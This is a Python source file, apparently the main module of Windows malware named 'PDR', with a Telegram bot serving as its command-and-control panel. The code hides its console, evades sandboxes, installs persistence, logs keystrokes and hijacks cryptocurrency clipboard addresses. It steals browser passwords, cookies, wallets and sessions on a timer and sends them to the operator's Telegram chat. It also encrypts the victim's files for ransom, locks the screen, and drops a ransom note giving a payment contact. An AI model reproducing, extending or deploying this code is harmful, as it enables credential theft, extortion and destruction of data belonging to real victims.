import os
import sys
import json
import time
import shutil
import random
import zipfile
import threading
import traceback
import ctypes
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

if sys.platform == "win32":
    try:
        hwnd = ctypes.windll.kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)
    except Exception:
        pass

LOG_PATH = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / "pdr_runtime.log"

def log(msg: str):
    try:
        with open(LOG_PATH, "a", encoding="utf-8") as f:
            f.write(f"[{time.strftime('%Y-%m-%d %H:%M:%S')}] {msg}\n")
    except Exception:
        pass

def log_exc(prefix: str):
    log(prefix + "\n" + traceback.format_exc())

ROOT = Path(__file__).resolve().parent

def load_config() -> dict:
    candidates = [
        ROOT / "config.json",
        Path(getattr(sys, "_MEIPASS", ROOT)) / "config.json",
        Path(sys.executable).resolve().parent / "config.json",
    ]
    for p in candidates:
        try:
            if p.exists():
                cfg = json.loads(p.read_text(encoding="utf-8"))
                log(f"config loaded from {p}")
                return cfg
        except Exception:
            log_exc(f"config read failed at {p}")
    log("FATAL: config.json not found anywhere")
    raise FileNotFoundError("config.json")

CONFIG = load_config()

BOT_TOKEN  = CONFIG.get("bot_token", "")
ADMIN_ID   = int(CONFIG.get("admin_id", 0) or 0)
C2_CHAT_ID = int(CONFIG.get("c2_chat_id") or ADMIN_ID)
INTERVAL   = int(CONFIG.get("collection_interval_min", 15)) * 60
MAX_MB     = int(CONFIG.get("exfil_max_mb", 49))
WORK       = Path(os.getenv("TEMP", "C:\\Windows\\Temp")) / f"pdr_{os.getpid()}"

MASTER_DIR = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
MASTER_FILE = MASTER_DIR / ".master"
DONE_MARKER = Path(os.getenv("LOCALAPPDATA", "C:\\")) / ".pdr_done"

_TOPIC_CACHE: dict = {}
_STOP_EVENT = threading.Event()
_BOT_INSTANCE = {"bot": None, "state": {}}

try:
    from core.sysinfo import sysinfo
    from core.stealth import is_sandboxed, sleep_jitter, hide_dir
    from core.crypto import aes_encrypt, aes_decrypt
    from core.exfil import send_zip, send_master
    from modules import browsers, wallets, grabber, clipper, keylogger, persistence, ransomware
    log("all core/module imports ok")
except Exception:
    log_exc("FATAL: import failed")
    raise

def _zip_dir(zip_path: Path, src: Path):
    with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as zf:
        for f in src.rglob("*"):
            if f.is_file():
                zf.write(f, f.relative_to(src))

def _hide_system(path: Path):
    try:
        ctypes.windll.kernel32.SetFileAttributesW(str(path), 0x02 | 0x04)
    except Exception:
        pass

def save_master(master: bytes):
    try:
        MASTER_DIR.mkdir(parents=True, exist_ok=True)
        _hide_system(MASTER_DIR)
        MASTER_FILE.write_bytes(aes_encrypt(master))
        _hide_system(MASTER_FILE)
        log(f"master saved: {MASTER_FILE}")
    except Exception:
        log_exc("save_master")

def load_master() -> bytes | None:
    try:
        if MASTER_FILE.exists():
            return aes_decrypt(MASTER_FILE.read_bytes())
    except Exception:
        log_exc("load_master")
    return None

def create_hwid_file():
    try:
        info = sysinfo()
        hwid = info["hostname"]
        desktop = Path.home() / "Desktop"
        if not desktop.exists():
            desktop = Path.home() / "Рабочий стол"
        if not desktop.exists():
            return
        text = (
            "=====================\n"
            "YOUR FILES ARE ENCRYPTED\n"
            "=====================\n\n"
            f"HWID: {hwid}\n\n"
            "Оплата и расшифровка: @poccu52 (Telegram)\n\n"
            "3 способа расшифровки:\n"
            "1. CMD (admin) → wissUnlock → пароль\n"
            "2. Отправь HWID боту — получишь .bat\n"
            "3. decrypt.exe master.bin\n"
        )
        (desktop / "HWID.txt").write_text(text, encoding="utf-8")
        log(f"HWID.txt created: {hwid}")
    except Exception:
        log_exc("create_hwid_file")

def _build_current_snapshot() -> Path:
    snap_dir = WORK / f"snap_{int(time.time())}"
    snap_dir.mkdir(parents=True, exist_ok=True)
    info = sysinfo()

    (snap_dir / "system.txt").write_text(
        "\n".join(f"{k}: {v}" for k, v in info.items()), encoding="utf-8"
    )

    try:
        br = browsers.collect()
        txt = []
        for fork, profiles in br.get("chromium", {}).items():
            for prof, data in profiles.items():
                txt.append(f"=== {fork} / {prof} ===")
                for login in data.get("logins", []):
                    txt.append(f"URL: {login.get('url')}\nUSER: {login.get('username')}\nPASS: {login.get('password')}\n")
                for cookie in data.get("cookies", []):
                    txt.append(f"COOKIE: {cookie.get('host')} | {cookie.get('name')}={cookie.get('value')}")
                txt.append("")
        for fork, profiles in br.get("firefox", {}).items():
            for prof, data in profiles.items():
                txt.append(f"=== {fork} / {prof} ===")
                for login in data.get("logins", []):
                    txt.append(f"URL: {login.get('hostname')}\nUSER: {login.get('username')}\nPASS: {login.get('password')}\n")
                txt.append("")
        (snap_dir / "browsers.txt").write_text("\n".join(txt), encoding="utf-8")
    except Exception:
        log_exc("snapshot browsers")

    try: wallets.collect(snap_dir / "wallets")
    except Exception: log_exc("snapshot wallets")
    try: grabber.collect(snap_dir / "sessions")
    except Exception: log_exc("snapshot grabber")

    try:
        kl = WORK / "keylog.txt"
        if kl.exists():
            shutil.copy2(kl, snap_dir / "keylog.txt")
    except Exception:
        pass

    zip_path = WORK / f"snap_{int(time.time())}.zip"
    _zip_dir(zip_path, snap_dir)
    shutil.rmtree(snap_dir, ignore_errors=True)
    return zip_path

def _stealer_loop_inner():
    _STOP_EVENT.wait(timeout=5)
    first = True
    while True:
        try:
            if _STOP_EVENT.is_set():
                _STOP_EVENT.clear()
                log("stop requested — immediate snapshot")
                snap = _build_current_snapshot()
                if snap.exists():
                    send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hostname"], snap, MAX_MB, cache=_TOPIC_CACHE)
                    snap.unlink(missing_ok=True)
                log("snapshot sent")

            if not first:
                shutil.rmtree(WORK, ignore_errors=True)
            first = False
            zip_path = _build_current_snapshot()
            if zip_path and zip_path.exists():
                log(f"collected zip: {zip_path} ({zip_path.stat().st_size} bytes)")
                send_zip(BOT_TOKEN, C2_CHAT_ID, sysinfo()["hostname"], zip_path, MAX_MB, cache=_TOPIC_CACHE)
                zip_path.unlink(missing_ok=True)
            shutil.rmtree(WORK, ignore_errors=True)
        except Exception:
            log_exc("stealer_loop iteration")
        _STOP_EVENT.wait(timeout=INTERVAL + random.randint(0, 120))
        _STOP_EVENT.clear()

def stealer_loop():
    log("stealer_loop started")
    while True:
        try:
            _stealer_loop_inner()
        except Exception:
            log_exc("stealer_loop crashed — restart in 30s")
            time.sleep(30)

def _start_wiss_unlock():
    try:
        if getattr(sys, "frozen", False):
            base = Path(sys.executable).resolve().parent
            candidates = [base / "wissUnlock.exe"]
            if hasattr(sys, "_MEIPASS"):
                candidates.insert(0, Path(sys._MEIPASS) / "wissUnlock.exe")
        else:
            base = Path(__file__).resolve().parent
            candidates = [base / "wissUnlock.exe"]

        src = None
        for c in candidates:
            if c.exists():
                src = c
                break
        if src is None:
            log("wissUnlock.exe not found")
            return

        dst_dir = Path(os.getenv("LOCALAPPDATA", str(Path.home()))) / "Microsoft" / "Windows" / "Themes" / "Caches"
        dst_dir.mkdir(parents=True, exist_ok=True)
        dst = dst_dir / "wissUnlock.exe"
        if not dst.exists():
            shutil.copy2(src, dst)
            _hide_system(dst)
            log(f"wissUnlock.exe copied to {dst}")

        import subprocess
        subprocess.Popen(
            [str(dst)],
            creationflags=0x08000000 | 0x00000008,
            close_fds=True,
        )
        log("wissUnlock.exe started")
    except Exception:
        log_exc("_start_wiss_unlock")

def bot_thread():
    log("bot_thread starting")
    try:
        import telebot
        from telebot import types
        log(f"telebot imported, version={getattr(telebot, '__version__', '?')}")
    except Exception:
        log_exc("telebot import failed — bot disabled")
        return

    if not BOT_TOKEN or ":" not in BOT_TOKEN:
        log(f"FATAL: bad BOT_TOKEN: {BOT_TOKEN[:10]}...")
        return
    if not ADMIN_ID:
        log("FATAL: bad ADMIN_ID")
        return

    try:
        bot = telebot.TeleBot(BOT_TOKEN, parse_mode="HTML")
        me = bot.get_me()
        log(f"bot authorized as @{me.username}")
    except Exception:
        log_exc("bot.get_me failed — check token/webhook")
        return

    _BOT_INSTANCE["bot"] = bot

    STATE = {
        "clipper":      bool(CONFIG.get("clipper", {}).get("enabled")),
        "keylogger":    True,
        "ransom":       bool(CONFIG.get("ransom", {}).get("enabled")),
        "collection":   True,
        "interval_min": INTERVAL // 60,
        "addresses":    CONFIG.get("clipper", {}).get("addresses", {}),
        "victims":      {},
        "masters":      {},
        "pending_bat":  {},
    }
    _BOT_INSTANCE["state"] = STATE

    my_hostname = sysinfo()["hostname"]
    STATE["victims"][my_hostname] = {
        "username": sysinfo()["username"],
        "os":       sysinfo()["os"],
        "time":     time.strftime("%Y-%m-%d %H:%M:%S"),
    }

    existing = load_master()
    if existing:
        STATE["masters"][my_hostname] = existing
        log(f"existing master loaded for {my_hostname}")

    def is_admin(msg):
        return msg.from_user and msg.from_user.id == ADMIN_ID

    def main_menu():
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🟢 Статус", callback_data="status"),
            types.InlineKeyboardButton("👥 Жертвы", callback_data="victims"),
        )
        kb.add(
            types.InlineKeyboardButton(f"📦 Сбор: {'ON' if STATE['collection'] else 'OFF'}", callback_data="toggle_collection"),
            types.InlineKeyboardButton(f"📝 Кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}", callback_data="toggle_keylogger"),
        )
        kb.add(
            types.InlineKeyboardButton(f"💰 Клиппер: {'ON' if STATE['clipper'] else 'OFF'}", callback_data="toggle_clipper"),
            types.InlineKeyboardButton(f"🔒 Авто-шифр: {'ON' if STATE['ransom'] else 'OFF'}", callback_data="toggle_ransom"),
        )
        kb.add(
            types.InlineKeyboardButton("⚡️ Собрать сейчас", callback_data="collect_now"),
            types.InlineKeyboardButton("🔐 Зашифровать всё", callback_data="encrypt_all"),
        )
        kb.add(
            types.InlineKeyboardButton("🖥 WinLocker", callback_data="winlock"),
            types.InlineKeyboardButton("🔓 Расшифровать по HWID", callback_data="decrypt_by_hwid"),
        )
        kb.add(
            types.InlineKeyboardButton("🔑 Узнать master", callback_data="show_master"),
            types.InlineKeyboardButton("⚙️ Интервал", callback_data="interval_menu"),
        )
        kb.add(
            types.InlineKeyboardButton("💳 Адреса", callback_data="addresses"),
        )
        return kb

    def back_menu():
        kb = types.InlineKeyboardMarkup()
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        return kb

    @bot.message_handler(commands=["start"])
    def cmd_start(msg):
        if not is_admin(msg):
            bot.reply_to(msg, "⛔")
            return
        bot.send_message(msg.chat.id,
            f"<b>PDR C2</b>\n"
            f"хост: <code>{my_hostname}</code>\n"
            f"жертв: <b>{len(STATE['victims'])}</b>",
            reply_markup=main_menu())

    @bot.message_handler(commands=["show_master"])
    def cmd_show_master(msg):
        if not is_admin(msg):
            return
        disk = load_master()
        if disk and my_hostname not in STATE["masters"]:
            STATE["masters"][my_hostname] = disk
        if not STATE["masters"]:
            bot.reply_to(msg, "нет master'ов")
            return
        for hwid, master in STATE["masters"].items():
            bot.send_message(msg.chat.id,
                f"<b>{hwid}</b>\n"
                f"hex: <code>{master.hex()}</code>\n"
                f"b64: <code>{__import__('base64').b64encode(master).decode()}</code>")

    @bot.callback_query_handler(func=lambda c: c.data == "menu")
    def cb_menu(c):
        bot.edit_message_text("выбери действие:", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "show_master")
    def cb_show_master(c):
        bot.answer_callback_query(c.id)
        disk = load_master()
        if disk and my_hostname not in STATE["masters"]:
            STATE["masters"][my_hostname] = disk
        if not STATE["masters"]:
            bot.send_message(c.message.chat.id, "нет master'ов", reply_markup=back_menu())
            return
        for hwid, master in STATE["masters"].items():
            bot.send_message(c.message.chat.id,
                f"<b>{hwid}</b>\n"
                f"hex: <code>{master.hex()}</code>\n"
                f"b64: <code>{__import__('base64').b64encode(master).decode()}</code>")

    @bot.callback_query_handler(func=lambda c: c.data == "status")
    def cb_status(c):
        txt = (f"<b>СТАТУС</b>\n"
               f"хост: <code>{my_hostname}</code>\n"
               f"📦 сбор: {'ON' if STATE['collection'] else 'OFF'}\n"
               f"⏱ интервал: {STATE['interval_min']} мин\n"
               f"📝 кейлоггер: {'ON' if STATE['keylogger'] else 'OFF'}\n"
               f"💰 клиппер: {'ON' if STATE['clipper'] else 'OFF'}\n"
               f"🔒 авто-шифр: {'ON' if STATE['ransom'] else 'OFF'}\n"
               f"👥 жертв: {len(STATE['victims'])}\n"
               f"🔑 master'ов: {len(STATE['masters'])}\n"
               f"📁 .master: {'есть' if MASTER_FILE.exists() else 'нет'}\n"
               f"📁 .pdr_done: {'есть' if DONE_MARKER.exists() else 'нет'}")
        bot.edit_message_text(txt, c.message.chat.id,
            c.message.message_id, reply_markup=back_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "collect_now")
    def cb_collect(c):
        log(f"collect_now callback from {c.from_user.id}")
        bot.answer_callback_query(c.id, "собираю…")
        bot.send_message(c.message.chat.id, "⚡️ сбор запущен, жди zip 5–30 сек")
        _STOP_EVENT.set()
        log("_STOP_EVENT set")

    @bot.callback_query_handler(func=lambda c: c.data == "encrypt_all")
    def cb_encrypt(c):
        bot.answer_callback_query(c.id, "шифрую файлы…")
        def _do():
            try:
                from Crypto.Random import get_random_bytes
                master = get_random_bytes(32)
                save_master(master)
                send_master(BOT_TOKEN, C2_CHAT_ID, my_hostname, master, cache=_TOPIC_CACHE)
                STATE["masters"][my_hostname] = master
                password = CONFIG.get("ransom", {}).get("password", "")
                stats = ransomware.run(
                    master, my_hostname,
                    f"pdr_{BOT_TOKEN.split(':')[0]}_bot",
                    WORK, password=password,
                    lock_screen=False, wallpaper=False,
                )
                try:
                    DONE_MARKER.write_text("1")
                except Exception:
                    pass
                _BOT_INSTANCE["bot"].send_message(
                    c.message.chat.id,
                    f"✅ зашифровано: {stats['encrypted']}\n"
                    f"пропущено: {stats['skipped']}\n"
                    f"helper: {stats.get('helper') or 'не найден'}\n"
                    f"wissUnlock: {stats.get('wissunlock') or 'не создан'}\n"
                    f"🔑 master сохранён в .master (скрыт)\n\n"
                    f"<b>Оплата и расшифровка: @poccu52 (Telegram)</b>\n"
                    f"<b>Пароль wissUnlock:</b> <code>6857474</code>\n"
                    f"<b>Пароль WinLocker:</b> <code>7282926728</code>",
                )
            except Exception as e:
                log_exc("encrypt_all")
                _BOT_INSTANCE["bot"].send_message(c.message.chat.id, f"⚠️ ошибка: {e}")
        threading.Thread(target=_do, daemon=True).start()

    @bot.callback_query_handler(func=lambda c: c.data == "winlock")
    def cb_winlock(c):
        bot.answer_callback_query(c.id, "запускаю winlocker…")
        def _do():
            try:
                from Crypto.Random import get_random_bytes
                master = get_random_bytes(32)
                save_master(master)
                send_master(BOT_TOKEN, C2_CHAT_ID, my_hostname, master, cache=_TOPIC_CACHE)
                STATE["masters"][my_hostname] = master
                password = CONFIG.get("ransom", {}).get("password", "")
                stats = ransomware.run(
                    master, my_hostname,
                    f"pdr_{BOT_TOKEN.split(':')[0]}_bot",
                    WORK, password=password,
                    lock_screen=True, wallpaper=True,
                )
                try:
                    DONE_MARKER.write_text("1")
                except Exception:
                    pass
                _BOT_INSTANCE["bot"].send_message(
                    c.message.chat.id,
                    f"🖥 WINLOCKER запущен\n"
                    f"✅ зашифровано: {stats['encrypted']}\n"
                    f"пропущено: {stats['skipped']}\n"
                    f"helper: {stats.get('helper') or 'не найден'}\n"
                    f"wissUnlock: {stats.get('wissunlock') or 'не создан'}\n"
                    f"🔑 master сохранён в .master (скрыт)\n\n"
                    f"<b>Оплата и расшифровка: @poccu52 (Telegram)</b>\n"
                    f"<b>Пароль wissUnlock:</b> <code>6857474</code>\n"
                    f"<b>Пароль WinLocker:</b> <code>7282926728</code>",
                )
            except Exception as e:
                log_exc("winlock")
                _BOT_INSTANCE["bot"].send_message(c.message.chat.id, f"⚠️ ошибка: {e}")
        threading.Thread(target=_do, daemon=True).start()

    @bot.callback_query_handler(func=lambda c: c.data == "decrypt_by_hwid")
    def cb_decrypt_hwid(c):
        bot.answer_callback_query(c.id)
        disk = load_master()
        if disk and my_hostname not in STATE["masters"]:
            STATE["masters"][my_hostname] = disk
        if not STATE["masters"]:
            bot.send_message(c.message.chat.id,
                "нет сохранённых master'ов.\n"
                "сначала зашифруй что-нибудь кнопкой 🔐",
                reply_markup=back_menu())
            return
        kb = types.InlineKeyboardMarkup(row_width=1)
        for hwid in STATE["masters"]:
            kb.add(types.InlineKeyboardButton(f"🔓 {hwid}", callback_data=f"dec_{hwid}"))
        kb.add(types.InlineKeyboardButton("✏️ ввести вручную", callback_data="dec_manual"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text("выбери HWID для расшифровки:",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data == "dec_manual")
    def cb_dec_manual(c):
        msg = bot.send_message(c.message.chat.id,
            "отправь HWID (hostname):", reply_markup=types.ForceReply())
        bot.register_next_step_handler(msg, _do_decrypt_by_hwid)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("dec_") and c.data != "dec_manual")
    def cb_dec_quick(c):
        hwid = c.data[len("dec_"):]
        _do_decrypt_by_hwid(c.message, hwid)

    def _do_decrypt_by_hwid(msg, hwid=None):
        if not is_admin(msg):
            return
        if hwid is None:
            hwid = msg.text.strip()
        if hwid not in STATE["masters"]:
            disk = load_master()
            if disk:
                STATE["masters"][my_hostname] = disk
                if my_hostname != hwid:
                    bot.reply_to(msg, f"⚠️ нет master'а для <code>{hwid}</code>\n"
                                     f"доступны: {', '.join(STATE['masters'].keys()) or '—'}")
                    return
            else:
                bot.reply_to(msg, f"⚠️ нет master'а для <code>{hwid}</code>\n"
                                 f"доступны: {', '.join(STATE['masters'].keys()) or '—'}")
                return

        master = STATE["masters"][hwid]
        import base64
        master_b64 = base64.b64encode(master).decode()

        bat = f"""@echo off
chcp 65001 >nul
setlocal

title unlock_{hwid}
color 0A

echo.
echo  ========================================
echo    unlock — File Recovery Tool
echo  ========================================
echo.

set "DECRYPT=%LOCALAPPDATA%\\Microsoft\\Windows\\Themes\\Caches\\decrypt.exe"
set "MASTER=%TEMP%\\master_{hwid}.bin"

if not exist "%DECRYPT%" (
    echo  [ERROR] decrypt.exe not found in Caches
    pause
    exit /b 1
)

echo  [1/2] writing master...
powershell -NoProfile -WindowStyle Hidden -Command "[IO.File]::WriteAllBytes('%MASTER%', [Convert]::FromBase64String('{master_b64}'))"

if not exist "%MASTER%" (
    echo  [ERROR] master write failed
    pause
    exit /b 1
)

echo  [2/2] decrypting files...
echo.

"%DECRYPT%" "%MASTER%" --silent

echo.
echo  [OK] All files decrypted.
echo.
pause
del /f /q "%MASTER%" 2>nul
del /f /q "%~f0" 2>nul
exit /b 0
"""
        bat_path = Path(os.getenv("TEMP", "C:\\")) / f"unlock_{hwid}.bat"
        bat_path.write_bytes(bat.encode("utf-8"))
        STATE["pending_bat"][hwid] = str(bat_path)

        with open(bat_path, "rb") as f:
            bot.send_document(
                ADMIN_ID, f,
                caption=f"🔓 unlock_{hwid}.bat\n\n"
                        f"<b>Отправить на ПК жертвы?</b>\n"
                        f"Жертва: <code>{hwid}</code>\n"
                        f"(если на её ПК запущен wissUnlock.exe)",
                reply_markup=types.InlineKeyboardMarkup().add(
                    types.InlineKeyboardButton("✅ Да, отправить", callback_data=f"sendbat_yes_{hwid}"),
                    types.InlineKeyboardButton("❌ Нет", callback_data=f"sendbat_no_{hwid}"),
                ),
            )

        bot.reply_to(msg,
            f"✅ unlock.bat для <code>{hwid}</code> готов.\n"
            f"master вшит в .bat.\n"
            f"Выбери, отправить ли на ПК жертвы.",
            reply_markup=back_menu())

    @bot.callback_query_handler(func=lambda c: c.data.startswith("sendbat_yes_"))
    def cb_sendbat_yes(c):
        hwid = c.data[len("sendbat_yes_"):]
        bat_path = STATE["pending_bat"].get(hwid)
        if not bat_path or not Path(bat_path).exists():
            bot.answer_callback_query(c.id, "файл не найден")
            return

        CMD_BOT_TOKEN = CONFIG.get("cmd_bot_token", "")
        if not CMD_BOT_TOKEN:
            bot.answer_callback_query(c.id, "cmd_bot_token не задан")
            return

        try:
            import requests
            with open(bat_path, "rb") as f:
                r = requests.post(
                    f"https://api.telegram.org/bot{CMD_BOT_TOKEN}/sendDocument",
                    data={
                        "chat_id": ADMIN_ID,
                        "caption": f"decrypt={hwid}",
                    },
                    files={"document": (f"unlock_{hwid}.bat", f, "application/octet-stream")},
                    timeout=60,
                )
            if r.ok:
                bot.answer_callback_query(c.id, "отправлено")
                bot.send_message(c.message.chat.id,
                    f"✅ unlock.bat отправлен в очередь для <code>{hwid}</code>.\n"
                    f"Если на ПК жертвы запущен <code>wissUnlock.exe</code> — он получит и выполнит.")
            else:
                bot.answer_callback_query(c.id, "ошибка отправки")
                bot.send_message(c.message.chat.id,
                    f"⚠️ ошибка cmd_bot: {r.text[:200]}")
        except Exception as e:
            bot.answer_callback_query(c.id, "ошибка")
            bot.send_message(c.message.chat.id, f"⚠️ {e}")

    @bot.callback_query_handler(func=lambda c: c.data.startswith("sendbat_no_"))
    def cb_sendbat_no(c):
        hwid = c.data[len("sendbat_no_"):]
        STATE["pending_bat"].pop(hwid, None)
        bot.answer_callback_query(c.id, "отменено")
        try:
            bot.edit_message_caption(
                chat_id=c.message.chat.id,
                message_id=c.message.message_id,
                caption=f"❌ отправка unlock.bat для <code>{hwid}</code> отменена",
            )
        except Exception:
            pass

    @bot.callback_query_handler(func=lambda c: c.data == "victims")
    def cb_victims(c):
        if not STATE["victims"]:
            bot.edit_message_text("жертв пока нет.", c.message.chat.id,
                c.message.message_id, reply_markup=back_menu())
            return
        kb = types.InlineKeyboardMarkup(row_width=1)
        for name, info in STATE["victims"].items():
            kb.add(types.InlineKeyboardButton(
                f"🖥 {name}", callback_data=f"victim_{name}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Жертвы ({len(STATE['victims'])})</b>",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("victim_"))
    def cb_victim(c):
        name = c.data.split("_", 1)[1]
        info = STATE["victims"].get(name, {})
        kb = types.InlineKeyboardMarkup(row_width=2)
        kb.add(
            types.InlineKeyboardButton("🔓 Расшифровать", callback_data=f"dec_{name}"),
            types.InlineKeyboardButton("🗑 Удалить", callback_data=f"drop_{name}"),
        )
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="victims"))
        bot.edit_message_text(
            f"<b>{name}</b>\nuser: {info.get('username','?')}\nos: {info.get('os','?')}\nlast: {info.get('time','?')}",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("toggle_"))
    def cb_toggle(c):
        k = c.data[len("toggle_"):]
        if k in STATE and isinstance(STATE[k], bool):
            STATE[k] = not STATE[k]
        bot.edit_message_text("обновлено.", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "interval_menu")
    def cb_int(c):
        kb = types.InlineKeyboardMarkup(row_width=4)
        for m in (1, 5, 15, 30, 60, 120, 240):
            kb.add(types.InlineKeyboardButton(f"{m}м", callback_data=f"set_interval_{m}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text("интервал:", c.message.chat.id,
            c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("set_interval_"))
    def cb_set_int(c):
        STATE["interval_min"] = int(c.data.split("_")[-1])
        bot.edit_message_text(f"интервал = {STATE['interval_min']} мин",
            c.message.chat.id, c.message.message_id, reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data == "addresses")
    def cb_addr(c):
        lines = "\n".join(f"<code>{k}</code>: {v}" for k, v in STATE["addresses"].items())
        kb = types.InlineKeyboardMarkup(row_width=2)
        for chain in STATE["addresses"]:
            kb.add(types.InlineKeyboardButton(f"✏️ {chain}", callback_data=f"edit_addr_{chain}"))
        kb.add(types.InlineKeyboardButton("⬅️ Назад", callback_data="menu"))
        bot.edit_message_text(f"<b>Адреса</b>\n{lines}",
            c.message.chat.id, c.message.message_id, reply_markup=kb)

    @bot.callback_query_handler(func=lambda c: c.data.startswith("edit_addr_"))
    def cb_edit(c):
        chain = c.data[len("edit_addr_"):]
        msg = bot.send_message(c.message.chat.id,
            f"новый адрес для <b>{chain}</b>:", reply_markup=types.ForceReply())
        bot.register_next_step_handler(msg, lambda m: _set_addr(m, chain))

    def _set_addr(m, chain):
        if not is_admin(m):
            return
        STATE["addresses"][chain] = m.text.strip()
        bot.reply_to(m, f"✅ {chain} = {STATE['addresses'][chain]}", reply_markup=main_menu())

    @bot.callback_query_handler(func=lambda c: c.data.startswith("drop_"))
    def cb_drop(c):
        STATE["victims"].pop(c.data[len("drop_"):], None)
        bot.edit_message_text("удалён", c.message.chat.id,
            c.message.message_id, reply_markup=main_menu())

    @bot.message_handler(content_types=["document"])
    def on_doc(msg):
        import re
        hostname = None
        if msg.caption:
            m = re.search(r"hwid=([^\s]+)", msg.caption)
            if m:
                hostname = m.group(1)
        if hostname:
            STATE["victims"].setdefault(hostname, {
                "username": "?", "os": "?",
                "time": time.strftime("%Y-%m-%d %H:%M:%S"),
            })
            log(f"victim registered: {hostname}")
        try:
            bot.forward_message(ADMIN_ID, msg.chat.id, msg.message_id)
        except Exception:
            log_exc("forward_message")

    @bot.message_handler(content_types=["text"])
    def on_text(msg):
        import re
        m = re.search(r"^master=([^\s]+)$", msg.text or "")
        if m and msg.reply_to_message and msg.reply_to_message.document:
            hwid = m.group(1)
            try:
                file_info = bot.get_file(msg.reply_to_message.document.file_id)
                data = bot.download_file(file_info.file_path)
                master = aes_decrypt(data)
                STATE["masters"][hwid] = master
                log(f"master saved for {hwid}")
                bot.reply_to(msg, f"🔑 master для <code>{hwid}</code> сохранён")
            except Exception:
                log_exc("master save")

    while True:
        try:
            log("bot polling start")
            bot.infinity_polling(timeout=30, long_polling_timeout=30)
        except Exception:
            log_exc("polling crashed — restart in 10s")
            time.sleep(10)

def start_persistent_modules():
    if CONFIG.get("clipper", {}).get("enabled"):
        try:
            clipper.Clipper(CONFIG["clipper"]["addresses"]).start()
            log("clipper started")
        except Exception:
            log_exc("clipper")
    try:
        keylogger.Keylogger(WORK / "keylog.txt").start()
        log("keylogger started")
    except Exception:
        log_exc("keylogger")

def enable_hidden_files():
    import winreg
    try:
        key_path = r"Software\Microsoft\Windows\CurrentVersion\Explorer\Advanced"
        with winreg.OpenKey(winreg.HKEY_CURRENT_USER, key_path, 0, winreg.KEY_SET_VALUE) as k:
            winreg.SetValueEx(k, "Hidden", 0, winreg.REG_DWORD, 1)
            winreg.SetValueEx(k, "ShowSuperHidden", 0, winreg.REG_DWORD, 1)
        ctypes.windll.shell32.SHChangeNotify(0x08000000, 0x0000, None, None)
        log("hidden files enabled in Explorer")
    except Exception:
        log_exc("enable_hidden_files")

def main():
    log("=== pdr.exe started ===")
    log(f"python={sys.version} frozen={getattr(sys,'frozen',False)}")

    if is_sandboxed():
        log("sandbox detected — exit")
        sys.exit(0)

    try:
        WORK.mkdir(parents=True, exist_ok=True)
        hide_dir(str(WORK))
        log(f"WORK={WORK}")
    except Exception:
        log_exc("WORK setup")

    create_hwid_file()

    try:
        persistence.install_all()
        log("persistence installed")
    except Exception:
        log_exc("persistence")

    enable_hidden_files()
    start_persistent_modules()

    # запуск wissUnlock.exe
    _start_wiss_unlock()

    # ВИНЛОКЕР С АВТОЗАПУСКОМ
    if DONE_MARKER.exists() and MASTER_FILE.exists():
        log("already encrypted — showing winlocker on startup")
        try:
            from modules import winlock_gui
            threading.Thread(target=winlock_gui.run, daemon=False).start()
        except Exception:
            log_exc("winlock on startup")
    else:
        if not DONE_MARKER.exists():
            try:
                DONE_MARKER.write_text("1")
            except Exception:
                pass
            log("auto-ransomware/winlocker disabled — use bot buttons")

    threading.Thread(target=bot_thread, daemon=True).start()
    stealer_loop()

if __name__ == "__main__":
    try:
        main()
    except Exception:
        log_exc("FATAL main")
        raise
